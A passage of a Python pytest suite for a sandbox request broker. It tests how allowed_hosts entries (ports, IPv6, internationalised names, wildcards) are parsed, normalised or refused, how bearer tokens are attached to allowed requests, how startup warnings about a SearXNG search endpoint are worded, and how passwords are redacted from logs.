            ("http", "0:0::1", 8080),
            "/v1/x",
        ),
        (
            "http://127.0.0.1:8080/search?q=a+b",
            {"allowed_hosts": ["127.0.0.1:8080"], "allowed_schemes": ["http"]},
            ("http", "127.0.0.1", 8080),
            "/search?q=a+b",
        ),
    ],
    ids=["query", "percent-encoded", "upper-case-host", "ipv6-port", "ipv6-spelling", "ipv4-port"],
)
def test_legitimate_urls_are_sent_unchanged(
    url: str,
    github: dict[str, object],
    destination: tuple[str, str, int],
    target: str,
    wire: _WireTap,
) -> None:
    broker = RequestBroker(credentials=_all_credentials(**github), config=_broker_config())

    result = broker.handle(_get(url))

    assert result["success"] is True, result
    [sent] = wire.sent
    assert sent.destination == destination
    assert sent.target == target
    assert sent.headers["Authorization"] == f"Bearer {_GITHUB_TOKEN}"


# --- allowed_hosts entries --------------------------------------------------------------


@pytest.mark.parametrize(
    ("entry", "host", "port", "normalized"),
    [
        ("api.github.com", "api.github.com", None, "api.github.com"),
        ("  API.GitHub.com ", "api.github.com", None, "api.github.com"),
        (" api.github.com:8443\t", "api.github.com", 8443, "api.github.com:8443"),
        ("api.github.com:8443", "api.github.com", 8443, "api.github.com:8443"),
        ("api.github.com:*", "api.github.com", "*", "api.github.com:*"),
        ("*.example.com:8443", "*.example.com", 8443, "*.example.com:8443"),
        ("*", "*", None, "*"),
        ("*:*", "*", "*", "*:*"),
        ("localhost:1", "localhost", 1, "localhost:1"),
        ("localhost:65535", "localhost", 65535, "localhost:65535"),
        ("127.0.0.1:8080", "127.0.0.1", 8080, "127.0.0.1:8080"),
        ("[::1]", "::1", None, "[::1]"),
        ("[::1]:8080", "::1", 8080, "[::1]:8080"),
        ("[::1]:*", "::1", "*", "[::1]:*"),
        ("::1", "::1", None, "[::1]"),
        ("[0:0::1]", "::1", None, "[::1]"),
        ("2001:DB8::1", "2001:db8::1", None, "[2001:db8::1]"),
        ("bücher.example", "xn--bcher-kva.example", None, "xn--bcher-kva.example"),
        ("*.BÜCHER.example:8443", "*.xn--bcher-kva.example", 8443, "*.xn--bcher-kva.example:8443"),
        ("xn--bcher-kva.example", "xn--bcher-kva.example", None, "xn--bcher-kva.example"),
        ("api-[0-9].example.com", "api-[0-9].example.com", None, "api-[0-9].example.com"),
    ],
)
def test_valid_allowed_hosts_entries(
    entry: str, host: str, port: int | str | None, normalized: str
) -> None:
    rule = HostRule.parse(entry)

    assert (rule.host, rule.port) == (host, port)
    assert str(rule) == normalized
    assert HostRule.parse(str(rule)) == rule


@pytest.mark.parametrize(
    "entry",
    [
        "",
        "   ",
        "api.github.com:",
        "api.github.com:0",
        "api.github.com:65536",
        "api.github.com:08080",
        "api.github.com:+443",
        "api.github.com:http",
        "api.github.com:8443:1",
        "https://api.github.com",
        "api.github.com/v1",
        "user@api.github.com",
        "api github.com",
        "api.github.com :8443",
        "api.github.com: 8443",
        "api.github.com\t:8443",
        "[::1] :8080",
        "api.github.com:8443 *",
        "api.github.com\\x",
        "[::1",
        "[::1]8080",
        "[::1]:",
        "[::1]:99999",
        "[api.github.com]",
        "[::1]:8080]",
        "::g",
        "*.bü*cher.example",
        "bü?cher.example",
        "bü[c]her.example",
        "bücher。example",
    ],
)
def test_malformed_allowed_hosts_entries_are_refused_by_name(entry: str) -> None:
    with pytest.raises(ValueError, match=r'allowed_hosts entry ".*" is malformed'):
        HostRule.parse(entry)


def test_a_malformed_entry_skips_the_integration_at_load(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    secrets = tmp_path / "secrets.yaml"
    secrets.write_text(
        "credentials:\n"
        "  github:\n"
        "    auth_type: bearer\n"
        "    token: t\n"
        '    allowed_hosts: ["api.github.com", "api.github.com:http"]\n'
        "  search:\n"
        "    auth_type: bearer\n"
        "    token: t\n"
        '    allowed_hosts: ["Localhost:8080", "BÜCHER.example", "::1"]\n',
        encoding="utf-8",
    )

    with caplog.at_level(logging.WARNING):
        loaded = load_secrets(str(secrets))

    assert "github" not in loaded
    assert "skipping integration 'github': allowed_hosts entry \"api.github.com:http\"" in (
        caplog.text
    )
    assert loaded["search"]["allowed_hosts"] == ["localhost:8080", "xn--bcher-kva.example", "[::1]"]


def test_a_malformed_entry_skips_the_integration_in_the_broker(
    caplog: pytest.LogCaptureFixture, wire: _WireTap
) -> None:
    credentials = _all_credentials(allowed_hosts=["api.github.com:99999"])

    with caplog.at_level(logging.WARNING):
        broker = RequestBroker(credentials=credentials, config=_broker_config())

    assert 'allowed_hosts entry "api.github.com:99999" is malformed' in caplog.text
    result = broker.handle(_get("https://api.github.com/repos/o/r"))
    assert result["reason"] == "integration 'github' not found in secrets.yaml"
    assert wire.sent == []


def test_a_malformed_entry_cannot_build_a_policy() -> None:
    record = copy.deepcopy(_github(allowed_hosts=["[::1]:"]))

    with pytest.raises(ValueError, match=r'allowed_hosts entry "\[::1\]:" is malformed'):
        Policy.from_record("github", record)


# --- The web_search endpoint at startup ------------------------------------------------


def _searxng(endpoint: str, **search: object) -> tuple[dict[str, Any], dict[str, Any]]:
    config = _broker_config()
    config["web_search"] = {"endpoint": endpoint, "format": "searxng", "max_results": 5}
    credentials = _credentials()
    credentials["_web_search"] = {
        **credentials["_web_search"],
        "allowed_schemes": ["http"],
        "allowed_hosts": ["localhost"],
        **search,
    }
    return credentials, config


def test_a_searxng_endpoint_on_a_non_default_port_warns_at_startup_and_is_refused(
    caplog: pytest.LogCaptureFixture, wire: _WireTap
) -> None:
    credentials, config = _searxng("http://localhost:8080/search")

    with caplog.at_level(logging.WARNING, logger="sandbox.broker"):
        broker = RequestBroker(credentials=credentials, config=config)

    [warning] = [record for record in caplog.records if "web_search.endpoint" in record.message]
    assert warning.levelno == logging.WARNING
    assert 'add "localhost:8080" to allowed_hosts' in warning.message
    result = broker.handle({"action": "web_search", "query": "q"})
    _assert_refused(
        result,
        "port 8080 not allowed for host localhost in integration '_web_search'; "
        'add "localhost:8080" to allowed_hosts',
        wire,
    )


def test_a_searxng_endpoint_with_its_port_entry_starts_quietly_and_is_sent_there(
    caplog: pytest.LogCaptureFixture, wire: _WireTap
) -> None:
    credentials, config = _searxng("http://localhost:8080/search", allowed_hosts=["localhost:8080"])

    with caplog.at_level(logging.WARNING, logger="sandbox.broker"):
        broker = RequestBroker(credentials=credentials, config=config)

    assert "web_search.endpoint" not in caplog.text
    result = broker.handle({"action": "web_search", "query": "q"})
    assert result["success"] is True, result
    [sent] = wire.sent
    assert sent.destination == ("http", "localhost", 8080)


@pytest.mark.parametrize(
    ("endpoint", "search", "fix"),
    [
        ("https://localhost/search", {}, 'add "https" to allowed_schemes'),
        ("http://search.example.net/search", {}, 'add "search.example.net" to allowed_hosts'),
        (
            "https://search.example.net:8443/search",
            {"allowed_schemes": ["https"]},
            'add "search.example.net:8443" to allowed_hosts',
        ),
    ],
)
def test_the_startup_warning_names_what_to_add(
    endpoint: str,
    search: dict[str, object],
    fix: str,
    caplog: pytest.LogCaptureFixture,
) -> None:
    credentials, config = _searxng(endpoint, **search)

    with caplog.at_level(logging.WARNING, logger="sandbox.broker"):
        RequestBroker(credentials=credentials, config=config)

    assert fix in caplog.text


def test_the_startup_warning_redacts_endpoint_userinfo(caplog: pytest.LogCaptureFixture) -> None:
    credentials, config = _searxng(f"http://u:{_PASSWORD}@localhost:8080/search")

    with caplog.at_level(logging.WARNING, logger="sandbox.broker"):
        RequestBroker(credentials=credentials, config=config)

    assert "web_search.endpoint http://[REDACTED]@localhost:8080/search" in caplog.text
    assert _PASSWORD not in caplog.text


def test_no_startup_warning_when_the_endpoint_is_allowed(caplog: pytest.LogCaptureFixture) -> None:
    with caplog.at_level(logging.WARNING, logger="sandbox.broker"):
        RequestBroker(credentials=_credentials(), config=_broker_config())

    assert "web_search.endpoint" not in caplog.text
